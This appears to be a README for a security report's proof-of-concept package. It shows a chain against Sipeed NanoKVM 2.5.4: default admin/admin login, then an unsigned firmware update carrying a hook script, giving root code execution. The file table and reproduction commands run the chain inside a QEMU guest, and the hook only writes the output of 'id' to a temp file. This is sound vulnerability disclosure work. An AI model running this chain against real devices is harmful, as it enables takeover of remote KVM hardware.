# B12-24 — Sipeed NanoKVM 2.5.4 proof of concept

Default web credentials `admin/admin` → admin session → unsigned offline update → root code execution.
Run only against a device or QEMU guest you are authorised to test (never a production NanoKVM).

| File | Purpose |
|---|---|
| `nanokvm_chain_poc.py` | HTTP chain PoC (Python 3 standard library + `openssl` CLI): controls, `admin/admin` login, authenticated APIs, optional unsigned update upload |
| `build_poc_package.sh` | Builds `nanokvm_9.9.9.tar.gz`: the firmware's `/kvmapp` tree + `hook.sh` after the shebang of `system/init.d/S95nanokvm`, `version` = 9.9.9 |
| `hook.sh` | The only attacker-added content: writes `/tmp/poc-update-hook.txt` containing `id` |
| `verify_static.sh` | Re-derives the static claims (shadow hash, symbols, source lines, rodata literals, init script) from the extracted image |
| `emu/prep.sh` | sha256 check, xz → MBR disk image, FAT/ext4 extraction (`debugfs`), fetch of the pinned Debian riscv64 kernel + static BusyBox |
| `emu/build_emu.sh` | Kernel modules, no-video `libkvm.so` stub, initramfs (`emu/init-poc`, `emu/report-poc`) |
| `emu/run_poc_vm.sh` | Starts `qemu-system-riscv64 -M virt -cpu thead-c906` with the vendor init/rcS, `snapshot=on`, port 80 forwarded to `127.0.0.1:<port>` |
| `emu/godis.py`, `emu/godis_summary.py` | Annotated Go listings (`llvm-objdump` + `go tool addr2line`, string/call resolution) |
| `emu/make_shots.py` | Builds the `shot.py` specs for `image/*.png` from the evidence files |

## Reproduce (paths relative to the report directory)

```sh
export PATH=$HOME/.local/go/bin:$HOME/.conda/envs/iotverify/bin:$PATH
R=$PWD
bash poc/emu/prep.sh                                   # firmware -> _work/{disk.img,boot,rootfs,linux}
bash poc/emu/build_emu.sh "$R"                          # stub built into _work/ram/libkvm.so
POC_LIBKVM="$R/_work/ram/libkvm.so" bash poc/build_poc_package.sh "$R/_work/rootfs" "$R/_work/pkg"
bash poc/emu/run_poc_vm.sh 46324 900                   # wait for "[B12] WEB_READY" in _work/poc-console.log
python3 poc/nanokvm_chain_poc.py --target http://127.0.0.1:46324 --package _work/pkg/nanokvm_9.9.9.tar.gz
# post-install view is printed between "[B12] AFTER_UPDATE_BEGIN/END" on the guest console
kill -TERM "$(cat _work/vm.pid)"; kill "$(cat _work/fifo_holder.pid)"; rm -rf _work
```

`POC_LIBKVM` is an emulation aid only (QEMU has no CVI video input); it is not needed on real hardware.
Without `--package` (or with `--skip-upload`) the script stops after the read-only authenticated APIs.
